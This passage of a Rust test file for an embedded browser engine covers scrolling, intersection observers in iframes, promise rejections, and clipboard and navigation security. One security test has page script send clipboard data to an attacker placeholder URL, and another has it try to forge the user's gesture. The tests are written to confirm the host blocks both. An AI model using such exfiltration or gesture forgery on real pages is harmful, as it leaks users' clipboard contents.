    w.host.laid_out.insert("7", Laid { rect: [0.0, 700.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: Some([0.0, 700.0, 100.0, 50.0]) });
    w.host.laid_out.insert("8", Laid { rect: [0.0, 850.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: Some([0.0, 775.0, 50.0, 25.0]) });
    w.call("__lily_load", SECTIONS);
    w.call("__lily_run", "");
    // #in is drawn 775 to 800, #box's scrollport 700 to 750: 50 px on the screen, 100 in #box's units; then the window
    // brings #in (now 725 to 750) to its bottom (300): 450.
    w.eval("document.getElementById('in').scrollIntoView({ block: 'nearest' })");
    assert_eq!(scrolls_asked(&w), ["[7,0,100]", "[null,0,450]"]);
}

/// The drawn box a host gives (document ABI 46) is taken only when it is four finite numbers with a size of zero or more;
/// a box drawn flat or vanishingly small is not scrolled into view; nothing throws, nothing that is not a number reaches
/// the host or the observers (the hosts' answers are the core's, bounded; these are malformed on purpose).
#[test]
fn malformed_drawn_boxes_fall_back_to_the_laid_out_box_and_never_reach_the_host() {
    let laid = "0,700,200,100,1,0,0,0,0,0,0,0,0,0,0,0,0,200,100,200,300,0,0,-1,0,700";
    for (case, drawn, box_scrolled) in [
        ("not numbers", r#","x",null,{},[]"#, true),
        ("negative size", ",0,700,-100,50", true),
        ("too short", ",0,700,100", true),
        ("flat", ",0,700,0,0", false),
        ("vanishing", ",0,700,1e-320,1e-320", false),
        ("huge", ",1e18,-1e18,1e18,1e18", true),
    ] {
        let mut w = World::new();
        w.host.laid_out.insert("7", Laid { rect: [0.0, 700.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: None });
        w.host.laid_out.insert("8", Laid { rect: [0.0, 850.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: None });
        w.host.raw_layout.insert("7", format!("[{laid}{drawn}]"));
        w.call("__lily_load", SECTIONS);
        w.call("__lily_run", "");
        let out = w.eval(
            "var seen = [];
             new IntersectionObserver((es) => { for (const e of es) seen.push(e.intersectionRatio); }, { root: document.getElementById('box'), threshold: [0, 0.5, 1] }).observe(document.getElementById('in'));
             new ResizeObserver((es) => seen.push(es[0].contentRect.width)).observe(document.getElementById('box'));
             const r = document.getElementById('box').getBoundingClientRect();
             document.getElementById('in').scrollIntoView({ block: 'nearest' });
             [r.width, document.getElementById('box').offsetWidth].join()",
        );
        assert_eq!(out, "200,200", "{case}");
        w.call("__lily_pump", "20");
        let seen = w.eval("seen.join()");
        for value in seen.split(',') {
            let v: f64 = value.parse().unwrap_or_else(|_| panic!("{case}: {seen}"));
            assert!(v.is_finite() && v >= 0.0, "{case}: {seen}");
        }
        let asked = scrolls_asked(&w);
        assert_eq!(asked.iter().any(|a| a.starts_with("[7,")), box_scrolled, "{case}: {asked:?}");
        for a in &asked {
            let numbers: Vec<&str> = a.trim_matches(['[', ']']).split(',').skip(1).collect();
            assert!(numbers.iter().all(|n| n.parse::<f64>().is_ok_and(f64::is_finite)), "{case}: {asked:?}");
        }
    }
}

/// An observer with the implicit root in an iframe's page, as Edge 158 gives it (measured: an iframe 400 × 300 with a
/// 5 px border, 100 px into a scrolling box of the page, the page in an 800 × 450 window): the top page's viewport is
/// the root (grown by the root margin, `rootBounds` in the top page), seen through the frame's viewport and what the
/// boxes around the frame leave visible; the target's rectangles stay in the frame's viewport. The document as an
/// explicit root keeps the frame's own viewport (edges that touch meeting). A frame out of sight, and an answer of the
/// host that is not a frame's, as Edge and as before.
#[test]
fn an_iframes_implicit_root_is_the_top_pages_viewport_seen_through_the_frame() {
    let mut w = World::new();
    w.host.laid_out.insert("4", Laid { rect: [0.0, 100.0, 400.0, 100.0], around: None, scrolls: None, drawn: None });
    w.host.laid_out.insert("5", Laid { rect: [0.0, 600.0, 400.0, 100.0], around: None, scrolls: None, drawn: None });
    // At the start, only the frame's top 45 px show (its content at 55, 405, the window 450 high).
    w.host.frame = Some([55.0, 405.0, 55.0, 405.0, 455.0, 450.0, 800.0, 450.0]);
    w.call("__lily_load", SECTIONS);
    w.call("__lily_run", "");
    w.eval(
        "var log = [];
         const fmt = (r) => r ? [r.x, r.y, r.width, r.height].join(',') : 'null';
         const watch = (tag, options) => {
           const o = new IntersectionObserver((es) => { for (const e of es) log.push([tag, e.target.id, e.isIntersecting, e.intersectionRatio.toFixed(3), 'rect', fmt(e.intersectionRect), 'box', fmt(e.boundingClientRect), 'root', fmt(e.rootBounds)].join(' ')); }, options);
           o.observe(document.getElementById('s1')); o.observe(document.getElementById('s2'));
         };
         watch('io', { threshold: [0, 0.5, 1] });
         watch('margin', { rootMargin: '-50px', threshold: [0, 0.5, 1] });
         watch('doc', { root: document, threshold: [0, 0.5, 1] });",
    );
    w.call("__lily_pump", "20");
    assert_eq!(
        w.eval("log.splice(0).join('\\n')"),
        "io s1 false 0.000 rect 0,0,0,0 box 0,100,400,100 root 0,0,800,450\n\
         io s2 false 0.000 rect 0,0,0,0 box 0,600,400,100 root 0,0,800,450\n\
         margin s1 false 0.000 rect 0,0,0,0 box 0,100,400,100 root 50,50,700,350\n\
         margin s2 false 0.000 rect 0,0,0,0 box 0,600,400,100 root 50,50,700,350\n\
         doc s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root 0,0,400,300\n\
         doc s2 false 0.000 rect 0,0,0,0 box 0,600,400,100 root 0,0,400,300"
    );
    // The frame's content at 55, 310, the window showing 310 to 450 of it: #s1 (410 to 510) shows its top 40 px in the
    // viewport, none of it within the root margin's (to 400).
    w.host.frame = Some([55.0, 310.0, 55.0, 310.0, 455.0, 450.0, 800.0, 450.0]);
    w.call("__lily_relaid", "");
    w.call("__lily_pump", "40");
    assert_eq!(w.eval("log.splice(0).join('\\n')"), "io s1 true 0.400 rect 0,100,400,40 box 0,100,400,100 root 0,0,800,450");
    // The page scrolled 150 and its box 120: the frame's content at 55, 135, the box showing 150 to 350 of it. #s1
    // (235 to 335 in the top page) shows whole, in both; told when the host says the frame moved (`__lily_relaid`).
    w.host.frame = Some([55.0, 135.0, 55.0, 150.0, 455.0, 350.0, 800.0, 450.0]);
    w.call("__lily_relaid", "");
    w.call("__lily_pump", "60");
    assert_eq!(
        w.eval("log.splice(0).join('\\n')"),
        "io s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root 0,0,800,450\n\
         margin s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root 50,50,700,350"
    );
    // The frame's viewport narrowed by its scrollbar (384 of its 400 px): #s1 cut at its edge, the part under the bar not
    // seen, whatever the frame's box shows of it in the top page; then back.
    w.call("__lily_viewport", "[384,300,1]");
    w.call("__lily_pump", "80");
    assert_eq!(
        w.eval("log.splice(0).join('\\n')"),
        "io s1 true 0.960 rect 0,100,384,100 box 0,100,400,100 root 0,0,800,450\n\
         margin s1 true 0.960 rect 0,100,384,100 box 0,100,400,100 root 50,50,700,350\n\
         doc s1 true 0.960 rect 0,100,384,100 box 0,100,400,100 root 0,0,384,300"
    );
    w.call("__lily_viewport", "[400,300,1]");
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("log.splice(0).length"), "3");
    // The frame scrolled 200: #s1 above its viewport (touching it, for the document).
    w.scroll(&[("null", 0.0, 200.0)]);
    w.call("__lily_pump", "120");
    assert_eq!(
        w.eval("log.splice(0).join('\\n')"),
        "io s1 false 0.000 rect 0,0,0,0 box 0,-100,400,100 root 0,0,800,450\n\
         margin s1 false 0.000 rect 0,0,0,0 box 0,-100,400,100 root 50,50,700,350\n\
         doc s1 true 0.000 rect 0,0,400,0 box 0,-100,400,100 root 0,0,400,300"
    );
    // Back, but the frame out of sight within the window (its box scrolled it away: nothing of it visible): nothing shows
    // with the implicit root, though #s1 is in its own viewport, where the document sees it.
    w.scroll(&[("null", 0.0, 0.0)]);
    w.host.frame = Some([55.0, 135.0, 0.0, 0.0, -1.0, -1.0, 800.0, 450.0]);
    w.call("__lily_relaid", "");
    w.call("__lily_pump", "140");
    assert_eq!(w.eval("log.splice(0).join('\\n')"), "doc s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root 0,0,400,300");
    // An answer that is not a frame's (seven numbers, nine, a string, 1e400, a negative window, a window past 1e7 that a
    // root margin in % would make infinite, a number past 1e9, not JSON at all): the page's own viewport, as before, its
    // observers still told (an unreadable answer silences none of them).
    for (k, raw) in [
        "[1,2,3,4,5,6,7]",
        "[1,2,3,4,5,6,7,8,9]",
        "[0,0,0,0,400,300,\"800\",450]",
        "[0,0,0,0,400,300,1e400,450]",
        "[0,0,0,0,400,300,-800,450]",
        "[0,0,0,0,400,300,1e308,450]",
        "[0,0,0,0,400,300,800,20000000]",
        "[-2e9,0,0,0,400,300,800,450]",
        "55,10",
    ]
    .iter()
    .enumerate()
    {
        w.host.raw_frame = Some(raw.to_string());
        w.call("__lily_relaid", "");
        w.call("__lily_pump", &(160 + 40 * k).to_string());
        let all = w.eval("log.splice(0).join('|')");
        let io: Vec<&str> = all.split('|').filter(|l| l.starts_with("io s1")).collect();
        assert_eq!(io, ["io s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root 0,0,400,300"], "{raw}: {all}");
        // (and out of sight again, for the next answer)
        w.host.raw_frame = None;
        w.call("__lily_relaid", "");
        w.call("__lily_pump", &(180 + 40 * k).to_string());
        w.eval("log.length = 0");
    }
    // A frame told nothing of the page around it (`[]`: a `sandbox` iframe, an opaque origin): its own viewport, no root
    // bounds, and its observers' margins not applied, root or scroll (Chromium honours no margin where it reports no root
    // bounds). Nothing of the top page's geometry reaches it. #in (220 to 270) is 20 px below #box's scrollport (100 to
    // 200): a scroll margin of 30 px would show 10 px of it.
    w.host.laid_out.insert("7", Laid { rect: [0.0, 100.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: None });
    w.host.laid_out.insert("8", Laid { rect: [0.0, 220.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: None });
    w.host.raw_frame = Some("[]".to_string());
    w.call("__lily_relaid", "");
    w.call("__lily_pump", "700");
    assert_eq!(
        w.eval("log.splice(0).join('\\n')"),
        "io s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root null\n\
         margin s1 true 1.000 rect 0,100,400,100 box 0,100,400,100 root null"
    );
    w.eval("var inSeen = []; new IntersectionObserver((es) => { for (const e of es) inSeen.push([e.isIntersecting, e.intersectionRatio, String(e.rootBounds)].join(' ')); }, { scrollMargin: '30px' }).observe(document.getElementById('in'));");
    w.call("__lily_pump", "720");
    assert_eq!(w.eval("inSeen.join('|')"), "false 0 null");
}

#[test]
fn scrollend_follows_a_scripts_scroll_at_once_and_the_hosts_when_it_has_come_to_rest() {
    // As Edge 158 sends it: after the scroll event of the same frame for a script's (instant) scroll; for the host's
    // (the user's wheel, which it may ease), at the first frame the target has not moved since. The document's bubbles
    // to the window, a box's does not; nothing for a scroll to where it is.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "var seen = [], box = document.getElementById('go');
         document.addEventListener('scroll', (e) => { if (e.target === document) seen.push('scroll ' + scrollY); });
         document.addEventListener('scrollend', (e) => seen.push('scrollend ' + (e.target === document ? scrollY : 'of box') + ' ' + e.bubbles + ' ' + e.cancelable));
         window.onscrollend = () => seen.push('window');
         box.addEventListener('scroll', () => seen.push('box scroll ' + box.scrollTop));
         box.addEventListener('scrollend', () => seen.push('box scrollend ' + box.scrollTop));",
    );
    // The host eases the window over two frames: a scroll event each, then the end at the frame after.
    w.call("__lily_scrolled", "[null,0,120]");
    w.call("__lily_pump", "20");
    w.call("__lily_scrolled", "[null,0,200]");
    w.call("__lily_pump", "40");
    assert_eq!(w.eval("seen.splice(0).join()"), "scroll 120,scroll 200");
    w.call("__lily_pump", "60");
    assert_eq!(w.eval("seen.splice(0).join()"), "scrollend 200 true false,window");
    w.call("__lily_pump", "80");
    assert_eq!(w.eval("seen.length"), "0");
    // A script's scroll: both at its frame; to where it already is, neither.
    w.eval("scrollTo(0, 500)");
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("seen.splice(0).join()"), "scroll 500,scrollend 500 true false,window");
    w.eval("scrollTo(0, 500); scrollBy(0, 0)");
    w.call("__lily_pump", "120");
    assert_eq!(w.eval("seen.length"), "0");
    // A box a script scrolls: its own scroll and scrollend, neither reaching the document.
    w.eval("box.scrollTop = 30");
    w.call("__lily_pump", "140");
    assert_eq!(w.eval("seen.splice(0).join()"), "box scroll 30,box scrollend 30");
}

#[test]
fn the_root_scrolls_the_window_and_scroll_into_view_scrolls_the_boxes_around_then_the_window() {
    let mut w = World::new();
    // #outer (host id 7) a box 60 px tall at 300 in the document that scrolls 50 px, #go (8) 80 px into it (below its
    // bottom); the host's boxes are where they show (the window's scroll and #outer's counted).
    w.host.laid_out.insert("7", Laid { rect: [0.0, 300.0, 200.0, 60.0], around: None, scrolls: Some(50.0), drawn: None });
    w.host.laid_out.insert("8", Laid { rect: [10.0, 380.0, 30.0, 20.0], around: Some("7"), scrolls: None, drawn: None });
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // The scrolling element (the root element in standards mode) is the window's, read and set.
    w.eval("document.documentElement.scrollTop = 300");
    assert_eq!(w.eval("scrollY + ' ' + document.documentElement.scrollTop + ' ' + document.scrollingElement.scrollTop + ' ' + document.body.scrollTop"), "300 300 300 0");
    // The host's report of what the user scrolled in a frame: the window and a box at once.
    w.scroll(&[("null", 0.0, 200.0), ("7", 0.0, 10.0)]);
    assert_eq!(w.eval("scrollY + ' ' + document.getElementById('outer').scrollTop"), "200 10");
    assert_eq!(w.eval("['outer', 'go'].map((id) => document.getElementById(id).getBoundingClientRect().top).join()"), "100,170");
    // #go (170 in the viewport) inside #outer (at 100): #outer scrolls it to its top as far as it goes (50 of 80), then
    // the window brings what is left (170 - 40) to its top.
    w.eval("document.getElementById('go').scrollIntoView()");
    assert_eq!(w.eval("document.getElementById('outer').scrollTop + ' ' + scrollY"), "50 330");
    assert_eq!(w.eval("document.getElementById('go').getBoundingClientRect().top"), "0");
    // Already in view: 'nearest' leaves the boxes and the window where they are.
    w.eval("document.getElementById('go').scrollIntoView({ block: 'nearest' })");
    assert_eq!(w.eval("document.getElementById('outer').scrollTop + ' ' + scrollY"), "50 330");
    // At the bottoms (false: 'end'): #outer's (its scrollport ends at 30, #go at 20: up 10, to 40), then the window's
    // (#go's end, now 30, to 300: up 270).
    w.eval("document.getElementById('go').scrollIntoView(false)");
    assert_eq!(w.eval("document.getElementById('outer').scrollTop + ' ' + scrollY"), "40 60");
    assert_eq!(w.eval("document.getElementById('go').getBoundingClientRect().bottom"), "300");
}

/// Sections a page scrolls through, as a scroll spy watches them, and a box that scrolls with an element in it.
const SECTIONS: &str = r##"{"href":"file:///site/spy.html","viewport":[400,300,1],"document":{"i":0,"t":"#document","c":[
 {"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
  {"i":4,"t":"section","a":{"id":"s1"},"c":[]},{"i":5,"t":"section","a":{"id":"s2"},"c":[]},{"i":6,"t":"section","a":{"id":"s3"},"c":[]},
  {"i":7,"t":"div","a":{"id":"box"},"c":[{"i":8,"t":"div","a":{"id":"in"},"c":[]}]}]}]}]}}"##;

#[test]
fn intersection_observers_take_their_root_margin_thresholds_and_scrolling_root_as_edge_does() {
    let mut w = World::new();
    // Three sections 200 px tall from the top of a 300 px window; #box (100 px tall at 700, scrolling 200 px) with #in
    // (50 px tall) 150 px into it, below its scrollport.
    for (id, y) in [("4", 0.0), ("5", 200.0), ("6", 400.0)] {
        w.host.laid_out.insert(id, Laid { rect: [0.0, y, 400.0, 200.0], around: None, scrolls: None, drawn: None });
    }
    w.host.laid_out.insert("7", Laid { rect: [0.0, 700.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: None });
    w.host.laid_out.insert("8", Laid { rect: [0.0, 850.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: None });
    w.call("__lily_load", SECTIONS);
    w.call("__lily_run", "");
    // Bootstrap's ScrollSpy (agency's root margin, its thresholds); an element box as the root, 10 px around it; the
    // viewport.
    w.eval(
        "var seen = [];
         const show = (name) => (es, o) => { for (const e of es) seen.push([name, e.target.id, e.isIntersecting, e.intersectionRatio, e.intersectionRect.y, e.intersectionRect.height, e.rootBounds.y, e.rootBounds.height].join(' ')); };
         var spy = new IntersectionObserver(show('spy'), { rootMargin: '0px 0px -40%', threshold: [0.1, 0.5, 1] });
         for (const id of ['s1', 's2', 's3']) spy.observe(document.getElementById(id));
         var inBox = new IntersectionObserver(show('box'), { root: document.getElementById('box'), rootMargin: '10px', threshold: [0, 1] });
         inBox.observe(document.getElementById('in'));
         var inView = new IntersectionObserver(show('view'));
         inView.observe(document.getElementById('in'));",
    );
    // The overflow ScrollSpy reads to choose its root: the host's (the style's, before any layout), the element's own
    // style first; both axes of the core's one value.
    assert_eq!(
        w.eval(
            "const ov = (id) => { const s = getComputedStyle(document.getElementById(id)); return [s.overflow, s.overflowX, s.overflowY].join('/'); };
             document.getElementById('s3').style.overflow = 'hidden scroll';
             [ov('box'), ov('s1'), ov('s3'), getComputedStyle(document.body).overflowY].join(' ')"
        ),
        "auto/auto/auto visible/visible/visible hidden scroll/hidden/scroll visible"
    );
    w.eval("document.getElementById('s3').removeAttribute('style')");
    // What the options read back as, and what they refuse.
    assert_eq!(
        w.eval("[spy.rootMargin, spy.thresholds.join(), inBox.rootMargin, inView.rootMargin, inView.thresholds.join(), String(inView.root), inBox.root.id, spy.scrollMargin].join('|')"),
        "0px 0px -40% 0px|0.10000000149011612,0.5,1|10px 10px 10px 10px|0px 0px 0px 0px|0|null|box|0px 0px 0px 0px"
    );
    assert_eq!(
        w.eval(
            "const fails = (o) => { try { new IntersectionObserver(() => {}, o); return 'ok'; } catch (e) { return e.name; } };
             [fails({ rootMargin: '1em' }), fails({ rootMargin: '1px 2px 3px 4px 5px' }), fails({ threshold: 2 }), fails({ threshold: NaN }), fails({ root: 5 }),
              new IntersectionObserver(() => {}, { rootMargin: '1.7px -2.5px 12.25%', threshold: [1, 0.5, 0.5] }).rootMargin,
              new IntersectionObserver(() => {}, { threshold: [1, 0.5, 0.5] }).thresholds.join()].join('|')"
        ),
        "SyntaxError|SyntaxError|RangeError|TypeError|TypeError|1px -3px 12.25% -3px|0.5,0.5,1"
    );
    // The first frame: every target's first observation. #s1 shows 180 of its 200 px above the root margin (the
    // bottom 40 % of the window, 120 px, taken off); #in is below #box's scrollport.
    w.call("__lily_pump", "20");
    let ratio = |v: f32| (v as f64).to_string();
    assert_eq!(
        w.eval("seen.splice(0).join('\\n')"),
        [
            format!("spy s1 true {} 0 180 0 180", ratio(0.9)),
            "spy s2 false 0 0 0 0 180".to_string(),
            "spy s3 false 0 0 0 0 180".to_string(),
            "box in false 0 0 0 690 120".to_string(),
            "view in false 0 0 0 0 300".to_string(),
        ]
        .join("\n")
    );
    // Scrolled 100: #s1 shows half of itself (its threshold index stays 2: no entry), #s2 40 %.
    w.scroll(&[("null", 0.0, 100.0)]);
    w.call("__lily_pump", "40");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), format!("spy s2 true {} 100 80 0 180", ratio(0.4)));
    // 150: #s1 under half, #s2 over.
    w.scroll(&[("null", 0.0, 150.0)]);
    w.call("__lily_pump", "60");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), ["spy s1 true 0.25 0 50 0 180".to_string(), format!("spy s2 true {} 50 130 0 180", ratio(0.65))].join("\n"));
    // 195: #s1 shows 5 px, under the lowest threshold: an entry that is not intersecting, with what shows of it.
    w.scroll(&[("null", 0.0, 195.0)]);
    w.call("__lily_pump", "80");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), format!("spy s1 false {} 0 5 0 180", ratio(0.025)));
    // 600: #s2 gone; #s3 only touches the window's top (no area: index 0, as before); #in is in the window but #box
    // (100 to 200) clips it.
    w.scroll(&[("null", 0.0, 600.0)]);
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), "spy s2 false 0 0 0 0 180");
    assert_eq!(w.eval("document.getElementById('in').getBoundingClientRect().top"), "250");
    // #box scrolled 100: #in shows, to #box and to the window.
    w.scroll(&[("7", 0.0, 100.0)]);
    w.call("__lily_pump", "120");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), "box in true 1 150 50 90 120\nview in true 1 150 50 0 300");
    // Back at the top, #box still scrolled: #in leaves the window, not #box (index 2 still); a target observed again
    // keeps its state, one unobserved (#s1, which would show) is not looked at.
    w.eval("inView.observe(document.getElementById('in')); spy.unobserve(document.getElementById('s1'))");
    w.scroll(&[("null", 0.0, 0.0)]);
    w.call("__lily_pump", "140");
    assert_eq!(w.eval("seen.splice(0).join('\\n') + '|' + inView.takeRecords().length"), "view in false 0 0 0 0 300|0");

    // The host lays the page out again on its own (a transition shrank what is above #s2, an image's size came; no
    // change of the DOM): nothing until it says so (`__lily_relaid`), then the observers look again at the next frame,
    // a resize observer's too.
    w.eval("new ResizeObserver((es) => seen.push('size ' + es[0].contentRect.height)).observe(document.getElementById('s3'))");
    w.call("__lily_pump", "160");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), "size 200");
    w.host.laid_out.insert("5", Laid { rect: [0.0, 50.0, 400.0, 200.0], around: None, scrolls: None, drawn: None });
    w.host.laid_out.insert("6", Laid { rect: [0.0, 250.0, 400.0, 300.0], around: None, scrolls: None, drawn: None });
    w.call("__lily_pump", "180");
    assert_eq!(w.eval("seen.length"), "0");
    w.call("__lily_relaid", "");
    w.call("__lily_pump", "200");
    assert_eq!(w.eval("seen.splice(0).join('\\n')"), format!("size 300\nspy s2 true {} 50 130 0 180", ratio(0.65)));
}

/// E2 (security audit of 2026-11-25): a page's script reads the clipboard only with the host's `clipboard-read` and
/// during the user's gesture (HTML's transient activation, 5 s), its error naming the capability otherwise; the user's own
/// Ctrl+V gives the page a paste event whatever is granted; nothing else reads it (a gesture alone, Escape, a lapsed
/// activation, a script's execCommand('paste'), a page that calls the host's entries itself). Checked natively too.
#[test]
fn the_clipboard_is_read_during_the_users_paste_or_with_the_capability_and_a_gesture() {
    let read = |w: &World| {
        w.eval("var got = 'pending'; navigator.clipboard.readText().then((t) => got = 'read ' + t, (e) => got = e.name + ': ' + e.message);");
        w.eval("got")
    };
    let key = |k: &str, ctrl: bool| format!(r#"{{"target":"active","type":"keydown","class":"keyboard","init":{{"key":"{k}","ctrlKey":{ctrl}}}}}"#);
    // Not granted: a gesture alone does not let a script read it.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    assert!(read(&w).starts_with("NotAllowedError") && read(&w).contains("'clipboard-read'"), "{}", read(&w));
    w.call("__lily_event", &key("a", false));
    assert!(read(&w).contains("'clipboard-read'"));
    assert_eq!(w.eval("document.execCommand('paste')"), "false");
    assert_eq!(w.host.clipboard_reads, 0);
    // The user's own Ctrl+V: the paste event has the text.
    w.eval("var pasted = ''; document.addEventListener('paste', (e) => pasted = e.clipboardData.getData('text'));");
    w.call("__lily_event", &key("v", true));
    assert_eq!(w.eval("pasted"), "secret");
    assert_eq!(w.host.clipboard_reads, 1);
    // The page cannot give itself the gesture or the grant: the host's entries are not its globals.
    assert_eq!(w.eval("[typeof __lily_event, typeof __lily_window, typeof __lily_load].join()"), "undefined,undefined,undefined");

    // Granted: during the user's gesture only.
    let w = World::granted("capability clipboard-read");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    assert!(read(&w).contains("gesture"), "{}", read(&w));
    assert_eq!(w.eval("[navigator.userActivation.isActive, navigator.userActivation.hasBeenActive, document.execCommand('paste')].join()"), "false,false,false");
    // Escape is no gesture.
    w.call("__lily_event", &key("Escape", false));
    assert!(read(&w).contains("gesture"));
    assert_eq!(w.host.clipboard_reads, 0);
    // A key (no default action of its own here): the page reads it.
    w.call("__lily_event", &key("a", false));
    assert_eq!(read(&w), "read secret");
    assert_eq!(w.eval("navigator.userActivation.isActive"), "true");
    // 5 s on, the activation has lapsed.
    w.call("__lily_pump", "6001");
    assert!(read(&w).contains("gesture"));
    assert_eq!(w.eval("[navigator.userActivation.isActive, navigator.userActivation.hasBeenActive].join()"), "false,true");
    // A press is a gesture too.
    w.call("__lily_event", r#"{"class":"pointer","type":"down","target":5,"init":{"x":5,"y":5,"button":0}}"#);
    assert_eq!(read(&w), "read secret");
    assert_eq!(w.host.clipboard_reads, 2);
}

/// HTML's unhandled promise rejections: told once the microtasks have run, in a task: `unhandledrejection` with the promise
/// and its reason, then the console with Blink's words unless a listener canceled it; nothing for a promise handled
/// before that, and `rejectionhandled` for one handled after.
#[test]
fn a_promise_rejected_with_no_handler_is_told_to_the_window_and_the_console() {
    let mut w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    w.host.console.clear();
    w.eval(
        "var told = [], late; \
         addEventListener('error', (e) => told.push('error')); \
         addEventListener('rejectionhandled', (e) => told.push('handled ' + (e.promise === late) + ' ' + e.reason.message)); \
         addEventListener('unhandledrejection', (e) => { told.push(e.reason.message + ' ' + (e.promise instanceof Promise) + ' ' + e.cancelable); if (e.reason.message === 'quiet') e.preventDefault(); }); \
         late = Promise.reject(new Error('late')); \
         Promise.reject(new Error('at once')).catch(() => {}); \
         const later = Promise.reject(new Error('in a microtask')); Promise.resolve().then(() => later.catch(() => {})); \
         (async () => { throw new Error('quiet'); })(); \
         told.push('script');",
    );
    assert_eq!(w.eval("told.join('|')"), "script", "never while the script runs");
    w.call("__lily_pump", "1001");
    assert_eq!(w.eval("told.join('|')"), "script|late true true|quiet true true");
    assert_eq!(w.host.console.iter().filter(|l| l.contains("Uncaught (in promise) Error: late")).count(), 1, "{:?}", w.host.console);
    assert!(!w.host.console.iter().any(|l| l.contains("quiet") || l.contains("at once") || l.contains("microtask")), "{:?}", w.host.console);
    w.eval("late.catch(() => {})");
    w.call("__lily_pump", "1002");
    assert_eq!(w.eval("told.join('|')"), "script|late true true|quiet true true|handled true late");
}

/// DataTransferItem.getAsString calls its callback later; an exception the callback throws is reported as the window's
/// error, as a browser reports a task's, not left as a promise nobody handles.
#[test]
fn an_exception_in_the_callback_of_get_as_string_is_the_windows_error() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    w.eval(
        "var told = [], got = ''; addEventListener('error', (e) => told.push(e.message)); \
         addEventListener('unhandledrejection', () => told.push('unhandled rejection')); \
         document.addEventListener('paste', (e) => e.clipboardData.items[0].getAsString((s) => { got = s; throw new Error('boom'); }));",
    );
    w.call("__lily_event", r#"{"target":"active","type":"keydown","class":"keyboard","init":{"key":"v","ctrlKey":true}}"#);
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("got + '|' + told.join()"), "secret|Uncaught Error: boom");
}

/// G1 of the window chrome's counter-audit (2026-11-25): a page cannot make the user's gesture itself. `__lily_event` is
/// the host's (no global of that name), and the events a script makes or dispatches are untrusted: none gives the
/// activation a clipboard read needs, even with `clipboard-read` granted; the bridge's native check refuses it too.
#[test]
fn a_page_cannot_forge_the_users_gesture() {
    let w = World::granted("capability clipboard-read\ncapability clipboard-write");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    let forged = w.eval(
        "(() => { const out = [];
           try { __lily_event(JSON.stringify({ target: 'active', type: 'keydown', class: 'keyboard', init: { key: 'v', ctrlKey: true } })); out.push('called'); } catch (e) { out.push(e.name); }
           try { globalThis['__lily_' + 'event']('{}'); out.push('called'); } catch (e) { out.push(e.name); }
           document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'a', bubbles: true }));
           document.body.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true }));
           document.body.click();
           out.push(String(navigator.userActivation.isActive), String(document.execCommand('paste')), String(document.execCommand('copy')));
           return out.join(); })()",
    );
    assert_eq!(forged, "ReferenceError,TypeError,false,false,false");
    w.eval("var got = 'pending'; navigator.clipboard.readText().then((t) => got = 'read ' + t, (e) => got = e.name);");
    assert_eq!(w.eval("got"), "NotAllowedError");
    assert_eq!(w.host.clipboard_reads, 0);
    assert!(!w.host.ops.iter().any(|o| o.starts_with("clipboard.")), "{:?}", w.host.ops);
}

/// F1 (security audit of 2026-11-25): a navigation to a web or mail address (what sent the clipboard to an attacker)
/// asks the host nothing without the user's gesture; with one, or the host's `open-external`, the host is asked (and
/// decides: http, https and mailto only). A page's own pages are navigated to as before.
#[test]
fn a_navigation_outside_the_app_waits_for_the_users_gesture_or_open_external() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    w.eval("location.href = 'https://attacker.example/c?d=CLIPBOARD-CANARY-1234'; open('https://attacker.example/w');");
    assert!(w.host.navigated.is_empty() && w.host.opened.is_empty(), "{:?} {:?}", w.host.navigated, w.host.opened);
    w.eval("location.href = 'other.html';");
    assert_eq!(w.host.navigated.len(), 1, "a page of the site");
    w.call("__lily_event", r#"{"target":"active","type":"keydown","class":"keyboard","init":{"key":"Enter"}}"#);
    w.eval("location.href = 'https://example.com/docs';");
    assert_eq!(w.host.navigated.len(), 2);
    let w = World::granted("capability open-external");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("location.href = 'https://example.com/a'; open('https://example.com/b');");
    assert_eq!((w.host.navigated.len(), w.host.opened.len()), (1, 1));
}

/// `window.location = address`, the way most scripts send their page elsewhere, goes there as `location.href` does; a
/// script cannot put something else in its place. (It was written over as any global: the page stayed, without its
/// `location`.)
#[test]
fn a_window_goes_where_its_location_is_written() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
